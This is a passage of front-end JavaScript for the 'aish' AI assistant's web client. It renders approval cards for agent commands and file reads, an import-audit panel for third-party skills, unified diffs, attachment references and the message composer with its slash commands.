  denyBtn.className = "deny";
  denyBtn.textContent = "Deny";
  denyBtn.onclick = () => answerCard(event.id, "deny", feedbackExtra(feedback));
  actionsRow.append(approveBtn, denyBtn);
  card.appendChild(actionsRow);
}

// The import auditor's block (#467 slice 3). Apart from the code-computed
// flags above it and never styled as a pass: the headline is aish's own
// sentence (an empty result reads "flagged nothing — this is not a verdict"),
// and each finding is a model's reading whose quote is a stranger's text —
// set with textContent, labelled as quoted from the skill.
function importAuditBlock(audit) {
  const box = document.createElement("div");
  box.className = "import-audit";
  const head = document.createElement("div");
  head.className = "import-audit-title";
  head.textContent = audit.headline || "";
  box.appendChild(head);
  for (const f of audit.findings || []) {
    const row = document.createElement("div");
    row.className = "import-audit-finding";
    const what = document.createElement("div");
    what.className = "import-audit-what";
    what.textContent = `${f.file} — ${f.label}: ${f.reason}`;
    const quote = document.createElement("div");
    quote.className = "import-audit-quote mono";
    quote.textContent = `quoted from the skill: “${f.quote}”`;
    row.append(what, quote);
    box.appendChild(row);
  }
  return box;
}

// An update's part of the import card (#467 slice 4c): what it replaces
// (aish's sentence), the package delta, what is not compared, then one diff
// per changed file — installed bytes against the bytes that will install.
// File names and diff lines are the publisher's text: every one is set as
// textContent (renderDiff draws each line that way), never as markup. The new
// files follow whole, below, as on an import card.
function importUpdateBlock(update) {
  const box = document.createElement("div");
  box.className = "import-update";
  const head = document.createElement("div");
  head.className = "import-update-title";
  head.textContent = update.summary || "";
  box.appendChild(head);
  if (update.changes) {
    const changes = document.createElement("div");
    changes.className = "import-update-changes";
    changes.textContent = update.changes;
    box.appendChild(changes);
  }
  for (const line of update.packages || []) {
    const row = document.createElement("div");
    row.className = "import-update-package";
    row.textContent = line;
    box.appendChild(row);
  }
  if (update.binaries) {
    const bin = document.createElement("div");
    bin.className = "import-skipped";
    bin.textContent = update.binaries;
    box.appendChild(bin);
  }
  for (const d of update.diffs || []) {
    const fileHead = document.createElement("div");
    fileHead.className = "import-file-head mono";
    fileHead.textContent = `${d.status}: ${d.path}` + (d.note ? `  (${d.note})` : "");
    box.appendChild(fileHead);
    if (d.diff) box.appendChild(renderDiff(d.diff));
  }
  return box;
}

function wrenchIcon() {
  return svgIcon("i-wrench", (make, svg) => {
    const g = make("g", { fill: "none", stroke: "currentColor", "stroke-width": "1.7",
      "stroke-linecap": "round", "stroke-linejoin": "round" });
    g.appendChild(make("path", {
      d: "M14.5 6a3.5 3.5 0 0 0-4.6 4.3l-4.8 4.8a1.5 1.5 0 0 0 2.1 2.1l4.8-4.8A3.5 3.5 0 0 0 18 8.5l-2 2-2-2 2-2A3.5 3.5 0 0 0 14.5 6Z",
    }));
    svg.appendChild(g);
  });
}

// The card header shows the file. In-project: the path relative to the working
// directory (design shows `config/http.py`). Outside the project: the FULL
// location, home-abbreviated (~/…) — a write to global config must NOT read
// like a file in the current project, or the user can't tell where it lands
// (#141 create_tool writes to ~/.config/aish/tools).
function relTarget(target) {
  const cwd = currentCwd || "";
  if (cwd && target.startsWith(cwd + "/")) return target.slice(cwd.length + 1);
  const home = target.match(/^\/(?:Users|home)\/[^/]+\//);
  return home ? "~/" + target.slice(home[0].length) : target;
}

// A unified diff rendered the way the design shows it (Screen 2d): no
// `---/+++/@@` plumbing (the filename is already in the header), a line-number
// gutter (old numbers for context/removals, new numbers for additions), and a
// tinted row per add/remove. `@@` hunks only seed the counters; a thin divider
// marks a gap between hunks.
function renderDiff(text) {
  const diff = document.createElement("div");
  diff.className = "diff";
  // Rows live in an inner box sized to the WIDEST line (`width: max-content`,
  // 100% floor); every row then fills that box, so each line's tinted
  // background paints uniformly across the full scroll width — like a terminal —
  // instead of stopping at its own (or the viewport's) edge and exposing bare
  // panel background when scrolled right (#68).
  const inner = document.createElement("div");
  inner.className = "diff-inner";
  diff.appendChild(inner);
  // Copy grabs the resulting file CONTENT (added + context lines, no +/-
  // markers or removed lines) — for a create that is the whole new file, for an
  // edit the post-edit view — which is far more useful to paste than raw diff.
  const contentLines = [];
  let oldNo = 0;
  let newNo = 0;
  let emitted = false;
  const rowEl = (cls, no, body) => {
    const row = document.createElement("div");
    row.className = "dl " + cls;
    const g = document.createElement("span");
    g.className = "dl-no";
    g.textContent = no == null ? "" : String(no);
    const t = document.createElement("span");
    t.className = "dl-tx";
    t.textContent = body.length ? body : " ";
    row.append(g, t);
    inner.appendChild(row);
    emitted = true;
  };
  const lines = text.split("\n");
  if (lines[lines.length - 1] === "") lines.pop(); // trailing newline artifact
  for (const line of lines) {
    if (line.startsWith("+++") || line.startsWith("---")) continue;
    const hunk = line.match(/^@@ -(\d+)(?:,\d+)? \+(\d+)(?:,\d+)? @@/);
    if (hunk) {
      oldNo = parseInt(hunk[1], 10);
      newNo = parseInt(hunk[2], 10);
      if (emitted) {
        const sep = document.createElement("div");
        sep.className = "dl gap";
        sep.textContent = "⋯";
        inner.appendChild(sep);
      }
      continue;
    }
    if (line.startsWith("+")) {
      rowEl("add", newNo++, line.slice(1));
      contentLines.push(line.slice(1));
    } else if (line.startsWith("-")) rowEl("del", oldNo++, line.slice(1));
    else if (line.startsWith("\\")) rowEl("ctx", null, line); // "\ No newline…"
    else {
      const body = line.startsWith(" ") ? line.slice(1) : line;
      rowEl("ctx", oldNo, body);
      contentLines.push(body);
      oldNo++;
      newNo++;
    }
  }

  // Pin wrap + copy top-right of a non-scrolling wrapper (tools stay put while
  // the diff scrolls sideways). Seed wrap from the global top-bar preference;
  // the per-card toggle then owns it (see syncDiffWrap for global overrides).
  const wrap = document.createElement("div");
  wrap.className = "diff-wrap";
  const softed = document.body.classList.contains("wrap");
  if (softed) diff.classList.add("diff-soft");
  const tools = document.createElement("div");
  tools.className = "term-tools";
  tools.append(
    diffWrapBtn(diff, softed),
    copyChip(() => contentLines.join("\n"), "copy file content"),
  );
  wrap.append(tools, diff);
  return wrap;
}

// The diff card's own wrap toggle: flips the diff between horizontal scroll
// (`white-space: pre`) and soft wrap (`pre-wrap`) via the `.diff-soft` class,
// independent of the global body.wrap (kept in sync by syncDiffWrap).
function diffWrapBtn(diff, on) {
  const b = document.createElement("button");
  b.type = "button";
  b.className = "term-tool term-wrap diff-wrap-btn" + (on ? " on" : "");
  b.title = "Wrap lines";
  b.innerHTML = WRAP_SVG;
  b.onclick = () => {
    b.classList.toggle("on");
    diff.classList.toggle("diff-soft");
  };
  return b;
}

// The out-of-roots warning shown on command/read cards whose target lives
// outside the session roots — the "Trust directory" button's context.
function escapeNote(escapes) {
  const note = document.createElement("div");
  note.className = "escape-note";
  note.textContent = `⚠ outside the trusted folders: ${escapes.join(", ")}`;
  return note;
}

// Why a command that would have run with no card is on a card after all
// (epic #462): aish's sandbox is not available, or it refused this command
// earlier in the chat. The text is the server's own observation; drawn as
// text, in the escape note's warning style, because it says the same kind
// of thing — approving this reaches further than an ordinary run.
function sandboxNote(text) {
  const note = document.createElement("div");
  note.className = "escape-note sandbox-note";
  note.textContent = `⚠ ${text}`;
  return note;
}

function buildReadCard(card, event) {
  // A read gate is still an "attention needed" card — the model wants a file
  // that is either sensitive (may hold secrets) or outside the project roots.
  // Same orange accent + structure as the command card so the two read as one
  // family; only the header wording and the missing $-command box differ.
  card.classList.add("approval-card", "danger");
  const outside = event.reason === "outside";
  const head = document.createElement("div");
  head.className = "card-head danger";
  head.innerHTML =
    `<span class="card-ico">${outside ? CARD_SHIELD : CARD_TRIANGLE}</span>` +
    `<span class="card-htext"><span class="card-htitle">Read file</span>` +
    `<span class="card-hsub"></span></span>`;
  head.querySelector(".card-hsub").textContent =
    outside ? "Outside the project directory" : "Sensitive — may contain secrets";
  card.appendChild(head);

  // The path in the same inset the command card uses for its $-line, minus the
  // shell dollar (nothing runs) — just the mono path and a copy chip.
  const box = document.createElement("div");
  box.className = "cmd-box";
  const code = document.createElement("span");
  code.className = "cmd-text mono";
  code.textContent = event.path;
  box.append(code, copyChip(() => code.textContent, "copy path"));
  card.appendChild(box);

  const escapes = event.escapes || [];
  if (escapes.length) card.appendChild(escapeNote(escapes));
  card.appendChild(intentBlock(event));

  const feedback = feedbackField();
  card.appendChild(feedback);

  const actionsRow = document.createElement("div");
  actionsRow.className = escapes.length ? "card-actions" : "card-actions even";
  const approveBtn = document.createElement("button");
  approveBtn.type = "button";
  approveBtn.className = "approve";
  approveBtn.textContent = "Approve";
  approveBtn.onclick = () => answerCard(event.id, "approve", feedbackExtra(feedback));
  actionsRow.appendChild(approveBtn);
  if (escapes.length) {
    const trustBtn = document.createElement("button");
    trustBtn.type = "button";
    trustBtn.className = "trust";
    trustBtn.textContent = "Trust dir";
    trustBtn.title = `add ${escapes.join(", ")} to the trusted folders until this chat closes`;
    trustBtn.onclick = () => answerCard(event.id, "approve_trust", feedbackExtra(feedback));
    actionsRow.appendChild(trustBtn);
  }
  const denyBtn = document.createElement("button");
  denyBtn.type = "button";
  denyBtn.className = "deny";
  denyBtn.textContent = "Deny";
  denyBtn.onclick = () => answerCard(event.id, "deny", feedbackExtra(feedback));
  actionsRow.appendChild(denyBtn);
  card.appendChild(actionsRow);
}

function onApprovalResolved(event) {
  // The activity trace already records the command and its "approved: <comment>"
  // outcome, so the card just disappears once decided — no lingering verdict
  // block duplicating what the timeline shows.
  const card = cards.get(event.id);
  if (!card) return;
  pendingCards = Math.max(0, pendingCards - 1);
  syncPendingApproval();
  card.remove();
  cards.delete(event.id);
  // Once nothing is left to decide, restore the timeline we auto-collapsed for
  // the card (#65) — but only if the user hasn't taken over its open state.
  if (pendingCards === 0 && currentTrace) {
    if (currentTrace.autoCollapsed) {
      currentTrace.el.classList.add("open");
      currentTrace.autoCollapsed = false;
      pinTrace(currentTrace);
    }
  }
}

// ---- composer + autocomplete ---------------------------------------------
// `let`, not `const`: terminal mode swaps this node for a fresh element (#156),
// so the reference is reassigned by swapComposerInput.
let input = $("input");

// Half-typed text must survive the reloads the app performs on itself (rev
// mismatch after a server upgrade) and PWA relaunches. Saved while typing,
// plus on pagehide to catch programmatically-set values (quick replies,
// history recall) that don't fire input events; cleared once the text is
// actually sent.
input.value = localStorage.getItem("aish-draft") || "";
loadHeldSends(); // anything a dead tab was holding ([PENDING-SEND])
if (input.value) requestAnimationFrame(() => resizeInput()); // grow to fit a multi-line draft
function saveDraft() {
  if (input.value) localStorage.setItem("aish-draft", input.value);
  else localStorage.removeItem("aish-draft");
}
addEventListener("pagehide", saveDraft);

// Prompt history recall (terminal/Slack convention): ArrowUp in an empty
// composer steps back through earlier prompts, ArrowDown forward to the
// saved draft. Seeded from replayed user events, so it survives reconnects.
const promptHistory = [];
let historyIndex = null; // null = not navigating
let historyDraft = "";

// [ATTACHMENT-NOTES-START]
// The server appends a line per attachment to the text of the user's turn
// ("[image attached: cat.png — you can see it; file at /…/uploads/cat.png]").
// That line is written FOR THE MODEL — it is how a backend without native
// vision is told a file exists, and how one with vision is told it may look.
// It was also rendered verbatim in the blue bubble, so sending a photo showed
// the owner a sentence addressed to somebody else, ending in an absolute path.
//
// This is the ONE place that knows the note format. The prose is not a display
// string that leaked; it IS the record — it goes into the model conversation
// and into the session log, so `reconstruct_events` replays a cold session by
// handing back that same text. A structured field on the event would describe
// only turns logged after today and this parser would still be needed for
// every older one, which is two owners of one fact. So: parse once, here, and
// let both the live path and the replay path render from the result.
// What a message SAYS an attachment is, in either form.
//
// `![[cat.png]]` is what messages hold now (#231): wiki-link style, as in
// Obsidian, name only for a file aish keeps and a full path for one that lives
// elsewhere. `uploadsDir` — sent once in the hello, since only the server knows
// where its own folder is — is what turns a bare name back into something
// `/file` will serve.
//
// The three bracketed prose forms below are what every message written before
// this says. They are still read and always will be: a chat log is never
// rewritten, so the old shape has to keep rendering for as long as the chat
// exists. They are never produced.
const EMBED_RE = /!\[\[([^\]\n]+)\]\]/g;
const EMBED_LINE_RE = /^!\[\[([^\]\n]+)\]\]$/;

function embedNote(ref) {
  const name = ref.split("/").pop() || ref;
  return { kind: kindOfFile(name), name, path: resolveAttachment(ref), ref };
}

function parseAttachmentNote(line) {
  const embed = EMBED_LINE_RE.exec(line.trim());
  if (embed) return embedNote(embed[1]);
  const native =
    /^\[(image|document) attached: (.+?) — you can (?:see|read) it; file at (.+)\]$/
      .exec(line.trim());
  if (native) return { kind: native[1], name: native[2], path: native[3] };
  const plain = /^\[attached file: (.+)\]$/.exec(line.trim());
  if (plain) {
    return { kind: "file", name: plain[1].split("/").pop() || plain[1], path: plain[1] };
  }
  return null;
}

// An embed carries no "what kind is this" word, because the kind is not a
// property of the message — it is what THIS backend could take, decided when the
// message was sent and true of nothing afterwards. For showing it, the name is
// enough and is what a file manager uses too.
function kindOfFile(name) {
  if (ATTACH_IMAGE_RE.test(name)) return "image";
  return /\.pdf$/i.test(name) ? "document" : "file";
}

// A reference with no directory in it names a file aish holds; anything else is
// already a path. With no uploads folder known yet (the first paint, before the
// hello lands) a bare name resolves to itself — the thumbnail then fails and
// falls back to naming the file, which is what a deleted file already does.
function resolveAttachment(ref) {
  if (ref.includes("/") || !uploadsDir) return ref;
  return `${uploadsDir.replace(/\/$/, "")}/${ref}`;
}

// {body, attachments} — what the owner wrote, and what they attached.
// A message as an ordered SEQUENCE (#233): runs of text and files, in the order
// they were written. `{type:"text"}` or `{type:"file", note, ownLine}`.
//
// EVERY FILE DRAWS THE SAME — full size, on its own line, breaking the text
// around it. A picture between two clauses pushes them apart:
//
//     This image ![[shot.png]] you should check.
//
//        This image
//        ┌────────────┐
//        │            │
//        └────────────┘
//        you should check.
//
// That is what Obsidian does with an embed, and it is the version that works:
// the position is kept AND the picture is legible. Sizing a picture to the
// height of the words beside it kept the position and lost the picture, which
// is backwards — a screenshot two lines tall is unreadable, and being read is
// the only reason it was sent (#234).
//
// `ownLine` is not about how it DRAWS, then; it is about how it was WRITTEN,
// and only the source derivations care. `messageBody` — what reuse re-sends and
// copy hands back — keeps a reference that was written inside a sentence
// exactly where it was, and drops one that was alone on its line because
// `recordSource` re-appends those. That is what makes copy round-trip.
// `real` — the `files` the server put on the event — is the list of references
// in THIS message that name a file that exists. Only the server can know that,
// and without it the browser guessed: someone writing ABOUT the notation got an
// attachment chip drawn over their words. Absent (an older server, an offline
// mirror written before this) means "no list", and every reference is taken at
// face value — the behaviour from before, never worse than it.
function messageParts(text, real) {
  const known = real ? new Set(real.map((f) => f.path)) : null;
  const isFile = (note) => !note.ref || !known || known.has(note.path);
  const parts = [];
  const lines = String(text == null ? "" : text).split("\n");
  let buffer = [];
  const flushText = () => {
    const run = buffer.join("\n");
    buffer = [];
    if (run.trim()) parts.push({ type: "text", text: run });
  };
  for (const line of lines) {
    const whole = parseAttachmentNote(line);
    if (whole && isFile(whole)) {      // the file IS the line
      flushText();
      parts.push({ type: "file", note: whole, ownLine: true });
      continue;
    }
    if (!whole && line.includes("![[")) {
      // One or more references inside a sentence: split the line around the
      // ones that name a real file, so the words either side keep their place
      // and the ones that name nothing stay words.
      let last = 0;
      EMBED_RE.lastIndex = 0;
      let match;
      let found = false;
      while ((match = EMBED_RE.exec(line)) !== null) {
        const note = embedNote(match[1]);
        if (!isFile(note)) continue;
        found = true;
        const before = line.slice(last, match.index);
        if (before) buffer.push(before);
        flushText();
        parts.push({ type: "file", note, ownLine: false });
        last = match.index + match[0].length;
      }
      if (found) {
        const rest = line.slice(last);
        if (rest) buffer.push(rest);
        continue;
      }
    }
    buffer.push(line);
  }
  flushText();
  return parts;
}

function splitAttachmentNotes(text, real) {
  return {
    body: stripAttachmentNotes(text, real),
    attachments: messageParts(text, real)
      .filter((p) => p.type === "file")
      .map((p) => p.note),
  };
}

// Lines that are nothing BUT a file, dropped. Everything else kept verbatim,
// inline references included. This is the derivation that has to preserve the
// message — reuse puts it back in the composer to be sent again — and it
// matches `message_body` in session.py.
function messageBody(text, real) {
  return messageParts(text, real)
    .filter((part) => part.type === "text" || !part.ownLine)
    .map((part) => (part.type === "text" ? part.text : `![[${part.note.ref}]]`))
    .join("")
    .trim();
}

// The DISPLAY derivation: same, except an inline reference becomes its name.
// A chat title reading "the error in , the fix like " has had its subject taken
// out, and one reading "the error in ![[shot.png]]" is showing notation. Matches
// `strip_attachment_notes` in session.py, which differs from `message_body` for
// exactly this reason — a title is read, a message is re-sent.
function stripAttachmentNotes(text, real) {
  return messageBody(text, real)
    .replace(EMBED_RE, (_m, ref) => ref.split("/").pop() || ref)
    .trim();
}

// The message back as SOURCE: what was typed, then one embed per file. Written
// from the parsed attachments rather than by keeping the original lines, so a
// message stored in the old prose form copies out in today's shape — one format
// leaves this app, whatever shape it was read in.
function recordSource(body, notes) {
  if (!notes || !notes.length) return body;
  // A file the body ALREADY names stays where it is; only files that had no
  // place in the text get appended (#233). Without this, copying a message
  // whose photo sits inside a sentence would hand back the photo twice.
  const named = new Set(
    messageParts(body).filter((p) => p.type === "file").map((p) => p.note.path),
  );
  const lines = notes
    .filter((note) => !named.has(note.path))
    .map((note) => `![[${attachmentRef(note)}]]`);
  if (!lines.length) return body;
  return body ? `${body}\n\n${lines.join("\n")}` : lines.join("\n");
}

// Name alone for a file aish holds, full path for one that lives elsewhere —
// the same rule the server stores by, so copying and re-sending round-trips.
function attachmentRef(note) {
  const dir = uploadsDir ? uploadsDir.replace(/\/$/, "") : "";
  return dir && note.path === `${dir}/${note.name}` ? note.name : note.path;
}
// [ATTACHMENT-NOTES-END]

function rememberPrompt(text) {
  if (text && promptHistory[promptHistory.length - 1] !== text) promptHistory.push(text);
  if (promptHistory.length > 100) promptHistory.shift();
  historyIndex = null;
}

// How many lines the composer is actually rendering. Measured rather than
// compared against a pixel constant, because the reading-size stepper (#118)
// scales this font — a fixed threshold means "two lines" at one setting and
// "three" at another. Used to decide when the field takes a row of its own.
function composerLines() {
  const cs = getComputedStyle(input);
  const line = parseFloat(cs.lineHeight) || parseFloat(cs.fontSize) * 1.35 || 24;
  const pad = (parseFloat(cs.paddingTop) || 0) + (parseFloat(cs.paddingBottom) || 0);
  return Math.max(1, Math.round((input.scrollHeight - pad) / line));
}

function resizeInput() {
  input.style.height = "auto";
  input.style.height = `${Math.min(input.scrollHeight, innerHeight * 0.24)}px`;
  // The MOMENT it wraps to a second line, let the field take the full composer
  // width with the buttons tucked onto a row below (#97) — a narrow multi-line
  // box beside the buttons wastes the screen, and the in-field clear button had
  // nowhere sensible to sit in a two-line box that was still sharing its row.
  // Not in terminal mode.
  //
  // Sticky (#114): going full-width makes the box wider, so the SAME text wraps
  // to fewer lines and scrollHeight drops back under the threshold — a bare
  // scrollHeight>72 test then flip-flops tall/short on every keystroke. Once
  // tall, stay tall until the input is fully cleared (or terminal mode takes
  // over), so it only collapses back when you've emptied it.
  const composer = $("composer");
  const stayTall = composer.classList.contains("tall") && input.value !== "";
  composer.classList.toggle("tall", !cmdMode && (composerLines() > 1 || stayTall));
  // The in-field clear button (and the padding that keeps it off the text)
  // rides on the same signal, so it can never disagree with the box.
  composer.classList.toggle("has-text", input.value !== "");
  updateEmptyHint(); // draft state gates the empty-chat hint (#132)
}

// [COMPOSER-SLOT-START]
// Two composer affordances, split by WHAT THEY ACT ON — the principle worth
// keeping when the next one is added:
//
//   the FIELD owns its own content  → clearing is a control inside the field
//                                     (the platform's clear button, where
//                                     everyone already looks), shown only when
//                                     there is something to clear
//   the ROW owns actions on the message → pasting is a button beside attach,
//                                     dictate and send, and is ALWAYS there
//
// They were one shared slot first (paste when empty, clear when not) and that
// read as clever until it met the actual flow: you type a few words and THEN
// paste — "review this: <url>", "what is this?" + the text — and a shared slot
// hides paste at precisely that moment. Mutually exclusive in the UI is not the
// same as mutually exclusive in use.
//
// Reading the clipboard on an explicit tap is also the user gesture the
// permission model wants, which is why this is a button and not something
// automatic.
function clearComposer() {
  if (input.value === "") return;
  input.value = "";
  saveDraft();
  resizeInput();
  input.focus();
}

async function pasteIntoComposer() {
  // On a phone there is no Cmd+V, so this button is the ONLY way the clipboard
  // reaches the composer — which is why it has to handle a copied IMAGE too,
  // not just text. read() gives both; readText() below is the fallback for
  // browsers without it, and it can only ever see text.
  if (navigator.clipboard && navigator.clipboard.read) {
    try {
      let text = "";
      const files = [];
      for (const item of await navigator.clipboard.read()) {
        const imageType = (item.types || []).find((t) => t.startsWith("image/"));
        if (imageType) {
          const blob = await item.getType(imageType);
          files.push(new File([blob], "", { type: imageType }));
        } else if ((item.types || []).includes("text/plain")) {
          text += await (await item.getType("text/plain")).text();
        }
      }
      for (const file of files) await uploadFile(file);
      if (text) composerInsert(text); // same insertion path the @/slash triggers use
      if (!files.length && !text) showToast("clipboard is empty");
      return;
    } catch {
      // Refused, or a clipboard this browser will not describe. Fall through:
      // readText is a narrower permission and often still answers.
    }
  }
  // navigator.clipboard is unavailable on insecure origins and can be refused;
  // say so rather than appearing to do nothing. The keyboard shortcut and the
  // tap-hold menu both still work, so this is a convenience, never the only way.
  try {
    const text = await navigator.clipboard.readText();
    if (!text) { showToast("clipboard is empty"); return; }
    composerInsert(text); // same insertion path the @/slash triggers use
  } catch {
    showToast("can't read the clipboard here — use tap-and-hold to paste");
  }
}
// [COMPOSER-SLOT-END]

// Put a previous prompt's text back in the composer. An EXPLICIT action (the
// reuse chip on the message), not a click on the whole bubble — the big bubble
// surface made stray taps clobber a draft (#155). Only fills an empty composer.
// [REUSE-PROMPT-START]
// Reuse restores the MESSAGE, not just its words (#230).
//
// Copy and reuse both read the body of the split ([ATTACHMENT-NOTES]) because
// the note lines are addressed to the model, not the reader. For copy that is
// the end of it — a clipboard holds text. For reuse it was a silent hole: the
// composer has an attachment zone, and a prompt that had been sent WITH a photo
// came back without one. Pressing send then asked the model to look at something
// that was not there, and nothing on screen said so; the composer looked exactly
// like a correct one.
//
// The files are still on disk under the uploads dir and the notes carry the name
// and the full path, so restoring them is only wiring. A file since deleted is
// not filtered out here — the composer chip fetches it through the same
// token-gated /file endpoint the transcript's thumbnails use, and falls back to
// naming it, which stays true.
function refillComposer(text, notes) {
  const body = stripAttachmentNotes(text);
  const files = (notes || []).filter((note) => note && note.path);
  if (!body && !files.length) return;
  if (input.value.trim() && input.value.trim() !== body) {
    showToast("clear the input first to reuse this prompt");
    return;
  }
  input.value = body;
  input.setSelectionRange(body.length, body.length);
  let added = false;
  for (const note of files) {
    if (attachments.some((a) => a.path === note.path)) continue;
    attachments.push({ name: note.name, path: note.path });
    added = true;
  }
  if (added) renderAttachments();
  resizeInput();
  input.focus();
}

// A chip (beside copy) that refills the composer with the message — its text
// and whatever was attached to it.
function reuseChip(getText, getNotes) {
  const btn = document.createElement("button");
  btn.type = "button";
  btn.className = "copy-chip"; // same styling, sits next to the copy chip
  btn.title = "reuse this prompt";
  btn.setAttribute("aria-label", "reuse this prompt");
  btn.append(pencilIcon());
  btn.onclick = () => refillComposer(getText(), getNotes ? getNotes() : []);
  return btn;
}
// [REUSE-PROMPT-END]

function recallHistory(key) {
  if (key === "ArrowUp") {
    if (!promptHistory.length || (input.value !== "" && historyIndex === null)) return false;
    if (historyIndex === null) {
      historyDraft = input.value;
      historyIndex = promptHistory.length;
    }
    if (historyIndex > 0) historyIndex -= 1;
    input.value = promptHistory[historyIndex];
  } else {
    if (historyIndex === null) return false;
    historyIndex += 1;
    if (historyIndex >= promptHistory.length) {
      historyIndex = null;
      input.value = historyDraft;
    } else {
      input.value = promptHistory[historyIndex];
    }
  }
  const end = input.value.length;
  input.setSelectionRange(end, end);
  resizeInput();
  return true;
}

const SLASH_COMMANDS = [
  ["/model", "switch model — opens the searchable picker"],
  ["/resume", "search & resume an earlier chat"],
  ["/delete", "open a chat, then Delete chat in its title menu"],
  ["/new", "fresh conversation in a new chat"],
  ["/fork", "branch this conversation into a new chat (original untouched)"],
  ["/compact", "distill Objective, Plan, and key conclusions into a linked new chat"],
  ["/learn", "save this conversation's learnings as skills/memory"],
  ["/feedback", "file a bug or idea as a GitHub issue"],
  ["/cd", "change working directory (re-anchors approval root)"],
  ["/add-dir", "allow auto-approved work in another tree"],
  ["/jobs", "list background jobs"],
  ["/browser", "open a page — or type anything to search — in aish's own browser"],
  ["/browser anon", "the separate profile web searches are read with"],
  ["/browser take", "take over this chat's paused browser tab to solve 2FA or CAPTCHA"],
  ["/watch", "see the page aish is on in this chat, as it works"],
  ["/chat", "show this chat's log path (copyable)"],
  ["/mic", "test speech recognition (mic diagnostic)"],
  ["/explain", "a turn's record, step by step — what each call was given, did and returned"],
  ["/objective", "this chat's objective — aish's reading of your goal, its sources and history"],
  ["/objective edit", "set the objective in your own words"],
  ["/plan", "aish's own plan for the objective — drop a task or ask for a replan"],
  ["/tasks", "your automations — pause, resume, run now or delete one"],
  ["/memory", "inspect saved memories, freshness, entities, skills, and context"],
  ["/mail", "inspect inbox triage, /mail actions (shadow/live queue), or /mail search <query>"],
  ["/who", "aish's files on people, organisations, accounts and interests"],
  ["/run-now", "run this chat's automation now (or /run-now <id>) — its schedule is unchanged"],
  ["/version", "show deployed SemVer, commit SHA, and GitHub release links"],
  ["/help", "about aish web"],
];

const suggest = { items: [], index: 0, kind: null, fragment: "" };

$("composer").addEventListener("submit", (e) => {
  e.preventDefault();
  submitInput();
});

// The composer's listeners live in named functions so they can be re-bound to
// the fresh #input node terminal mode swaps in (attachInputListeners, #156).
// [ENTER-START]
function onInputKeydown(e) {
  // Cmd/Ctrl+Enter SENDS, in either mode and whatever the draft holds — a
  // multi-line prose draft has no bare-Enter send path (below), so the chord
  // is the desktop keyboard's way to fire one. It runs ahead of the suggestion
  // popup: holding a modifier means "send what I typed", not "complete it".
  if (e.key === "Enter" && (e.metaKey || e.ctrlKey) && !e.altKey) {
    e.preventDefault();
    submitInput();
    return;
  }
  if (!$("suggest").hidden) {
    if (e.key === "ArrowDown" || e.key === "ArrowUp") {
      e.preventDefault();
      suggest.index = (suggest.index + (e.key === "ArrowDown" ? 1 : -1)
        + suggest.items.length) % suggest.items.length;
      paintSuggest();
      return;
    }
    if (e.key === "Tab" || e.key === "Enter") {
      const chosen = suggest.items[suggest.index];
      // Re-completing an already-exact command would be a no-op, so Enter falls
      // through instead: to the terminal-mode run below, or — in prose — to the
      // single-line send below (an exactly-typed slash is one line by nature).
      const exact = (suggest.kind === "slash" || suggest.kind === "cmd")
        && chosen[0] === input.value.trim();
      if (e.key === "Tab" || !exact) {
        e.preventDefault();
        acceptSuggestion(chosen);
        return;
      }
      if (!cmdMode) hideSuggest();
    }
    if (e.key === "Escape") {
      // First Esc only closes the suggestion popup; a second one leaves the
      // mode (#143) — so don't let this bubble to the global escapeExit.
      e.stopPropagation();
      hideSuggest();
      return;
    }
  }
  if ((e.key === "ArrowUp" || e.key === "ArrowDown") && recallHistory(e.key)) {
    e.preventDefault();
    return;
  }
  // Enter submits in terminal mode — that mode is a shell prompt and running
  // the command is the whole point of it (#100).
  if (e.key === "Enter" && !e.shiftKey && cmdMode) {
    e.preventDefault();
    submitInput();
    return;
  }
  // In prose, bare Enter sends only while the draft is SINGLE-LINE (owner
  // call, 2026-09-13, revising #170's button-only rule): Shift+Enter inserts
  // a newline, and once the field holds one every further Enter is a newline
  // too — a deliberately multi-line draft can never be fired by a stray
  // Return. The isComposing guard keeps an IME's commit-Return from sending;
  // Alt+Enter stays a newline (a send must not be reachable by a near-miss).
  if (e.key === "Enter" && !e.shiftKey && !e.altKey && !e.isComposing
      && !input.value.includes("\n")) {
    e.preventDefault();
    submitInput();
  }
}

// iOS soft keyboards don't fire a reliable Enter keydown on a <textarea> — the
// return key arrives as a beforeinput/insertLineBreak. In terminal mode that
// key must RUN the command like a real shell, not drop a newline. Desktop is
// handled by the keydown above (which cancels this default), so no double-run.
// Prose deliberately keeps the newline here even for a single-line draft: the
// soft-keyboard Return is indistinguishable from the ones dictation and
// autocorrect emit (the #170 scar), so on touch the send button stays the
// only send path.
function onInputBeforeInput(e) {
  if (cmdMode && e.inputType === "insertLineBreak") {
    e.preventDefault();
    submitCommand();
  }
}
// [ENTER-END]

function onInputInput() {
  // `!` as the sole character of an empty composer enters terminal mode (#100),
  // consuming the `!` — the mode's prompt implies it from then on.
  if (!cmdMode && input.value === "!") { enterCmdMode(); return; }
  // Terminal mode owns the input: no chat draft or history-recall, but it has
  // its own command/file autocomplete (updateSuggest branches on cmdMode).
  if (cmdMode) { resizeInput(); updateSuggest(); return; }
  if (!input.value) pendingSpeak = false; // cleared a dictated draft → don't speak the reply
  historyIndex = null; // typing leaves history-recall mode
  saveDraft();
  resizeInput();
  updateSuggest();
}

// Bind every composer listener to `el`. Terminal mode swaps #input for a fresh
// node (so iOS reads the terminal keyboard attributes at first focus — #156),
// and this re-binds the same handlers to whichever node is currently active.
function attachInputListeners(el) {
  el.addEventListener("focus", updateScrollButton);  // arrows hide on focus (#115)
  el.addEventListener("blur", updateScrollButton);
  el.addEventListener("keydown", onInputKeydown);
  el.addEventListener("beforeinput", onInputBeforeInput);
  el.addEventListener("input", onInputInput);
  el.addEventListener("paste", onInputPaste);
}
attachInputListeners(input);
installFileDrop(window, document.body);

// The preview's own input. The ✕ is a plain button; everything else is
// pointer-driven ([PREVIEW-GESTURE]) — a click handler alongside it would fire
// a second time at the end of every drag and tap.
$("preview-close").onclick = closePreview;
$("preview-save").onclick = () => {
  const target = previewSaveTarget();
  if (target) saveAttachment(target.file, target.name);
};
// Share starts fetching on the PRESS and opens the sheet on the release, which
// is what keeps the sheet inside the gesture iOS will open one for. Both read
// the target at the moment of the touch — a swipe moves the file under them.
$("preview-share").addEventListener("pointerdown", () => {
  const target = previewSaveTarget();
  if (target) primeShare(target.file, target.name);
});
$("preview-share").onclick = () => {
  const target = previewSaveTarget();
  if (target) shareAttachment(target.file, target.name);
};
$("preview").addEventListener("pointerdown", previewDown);
$("preview").addEventListener("pointermove", previewMove, { passive: false });
$("preview").addEventListener("pointerup", previewUp);
$("preview").addEventListener("pointercancel", previewUp);
